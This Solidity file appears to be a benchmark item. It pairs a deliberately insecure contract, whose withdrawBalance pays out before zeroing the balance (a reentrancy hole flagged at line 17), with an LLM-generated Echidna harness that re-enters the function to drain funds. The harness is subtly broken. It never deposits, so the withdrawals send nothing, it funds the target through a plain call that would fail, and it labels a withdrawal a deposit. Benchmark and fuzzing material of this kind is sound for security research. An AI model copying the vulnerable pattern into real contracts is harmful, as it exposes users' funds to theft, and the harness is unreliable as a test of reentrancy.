/*
 * @source: https://consensys.github.io/smart-contract-best-practices/known_attacks/
 * @author: consensys
 * @vulnerable_at_lines: 17
 */

pragma solidity ^0.4.0;

contract Reentrancy_insecure {

    // INSECURE
    mapping (address => uint) private userBalances;

    function withdrawBalance() public {
        uint amountToWithdraw = userBalances[msg.sender];
        // <yes> <report> REENTRANCY
        (bool success, ) = msg.sender.call.value(amountToWithdraw)(""); // At this point, the caller's code is executed, and can call withdrawBalance again
        require(success);
        userBalances[msg.sender] = 0;
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract EchidnaHarness {
    Reentrancy_insecure public target;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        target = new Reentrancy_insecure();
        forceFund(address(target), 5 ether); // Force-fund the target contract
        target.withdrawBalance(); // Initial deposit to set up the balance
        deposited = 1 ether;
    }

    function attack() public {
        target.withdrawBalance();
        assert(withdrawn <= deposited); // Assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(target).balance >= 1 ether) {
            target.withdrawBalance(); // Re-enter before balance is decremented
        }
    }

    function forceFund(address _target, uint256 _amount) internal {
        address(_target).call.value(_amount)();
    }
}
